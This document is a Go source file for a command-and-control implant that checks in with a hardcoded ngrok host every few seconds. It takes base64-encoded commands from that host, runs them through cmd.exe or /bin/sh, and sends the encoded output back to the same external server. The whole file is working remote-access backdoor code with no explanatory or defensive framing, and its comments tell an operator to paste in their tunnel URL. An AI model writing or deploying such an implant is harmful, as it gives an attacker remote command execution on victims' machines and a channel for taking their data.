package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"os/exec"
	"runtime"
	"time"
)

type Command struct {
	ID      string `json:"id"`
	Payload string `json:"payload"`
}

const (
	// PASTE YOUR CURRENT NGROK URL HERE
	ServerURL = "https://tula-aortal-unegoistically.ngrok-free.dev/checkin"
	AgentID   = "AG-001"
	Jitter    = 5
)

func main() {
	fmt.Printf("[*] Agent %s starting on %s...\n", AgentID, runtime.GOOS)
	for {
		cmd, err := checkIn()
		if err != nil {
			fmt.Printf("[!] Connection failed: %v\n", err)
		} else if cmd != nil {
			handleCommand(cmd)
		}
		time.Sleep(time.Duration(Jitter) * time.Second)
	}
}

func checkIn() (*Command, error) {
	data := map[string]string{"agent_id": AgentID}
	jsonData, _ := json.Marshal(data)
	resp, err := http.Post(ServerURL, "application/json", bytes.NewBuffer(jsonData))
	if err != nil { return nil, err }
	defer resp.Body.Close()
	
	if resp.StatusCode == http.StatusOK {
		var cmd Command
		json.NewDecoder(resp.Body).Decode(&cmd)
		return &cmd, nil
	}
	return nil, nil
}

func handleCommand(cmd *Command) {
    // Decode the command received from the server
    decodedCmd, _ := base64.StdEncoding.DecodeString(cmd.Payload)
    fmt.Printf("[*] Executing: %s\n", string(decodedCmd))

    var shell, flag string
    if runtime.GOOS == "windows" { shell = "cmd.exe"; flag = "/C" } else { shell = "/bin/sh"; flag = "-c" }
    
    out, _ := exec.Command(shell, flag, string(decodedCmd)).CombinedOutput()
    
    // Encode the result before sending it back
    encodedOut := base64.StdEncoding.EncodeToString(out)
    sendResults(encodedOut)
}

func sendResults(output string) {
    // This MUST match your current active Ngrok URL
    resultsURL := "https://tula-aortal-unegoistically.ngrok-free.dev/results"
    
    // Create the data packet with your Agent ID and the encoded output
    resultData := map[string]string{
        "agent_id": AgentID, 
        "output":   output,
    }
    
    jsonData, _ := json.Marshal(resultData)
    
    // Send the POST request to the server
    resp, err := http.Post(resultsURL, "application/json", bytes.NewBuffer(jsonData))
    if err != nil {
        fmt.Printf("[!] Failed to send results: %v\n", err)
        return
    }
    defer resp.Body.Close()
}